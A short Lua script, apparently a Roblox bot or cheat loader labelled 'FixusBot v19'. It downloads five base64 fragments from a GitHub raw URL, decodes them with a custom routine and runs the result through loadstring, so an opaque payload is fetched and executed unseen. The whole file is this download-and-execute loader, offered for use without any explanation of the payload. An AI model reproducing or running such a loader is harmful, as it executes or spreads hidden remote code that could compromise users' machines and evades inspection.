-- FixusBot v19
local base = "https://raw.githubusercontent.com/marcelobatizado-commits/VoidSky/main/"
local parts = {}
for i = 0, 4 do
	local x = game:HttpGet(base .. "b64_" .. i .. ".txt")
	assert(x and #x > 10, "b64 part " .. i)
	parts[#parts+1] = x
end
local b64 = table.concat(parts)
local alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
local function decode(data)
	data = string.gsub(data, "[^"..alphabet.."=]", "")
	return (data:gsub(".", function(x)
		if x == "=" then return "" end
		local r, f = "", (alphabet:find(x) or 1)-1
		for i = 6, 1, -1 do
			r = r .. (f % 2^i - f % 2^(i-1) > 0 and "1" or "0")
		end
		return r
	end):gsub("%d%d%d?%d?%d?%d?%d?%d?", function(x)
		if #x ~= 8 then return "" end
		local c = 0
		for i = 1, 8 do c = c + (x:sub(i,i) == "1" and 2^(8-i) or 0) end
		return string.char(c)
	end))
end
local fn, err = loadstring(decode(b64))
if not fn then error(err) end
fn()
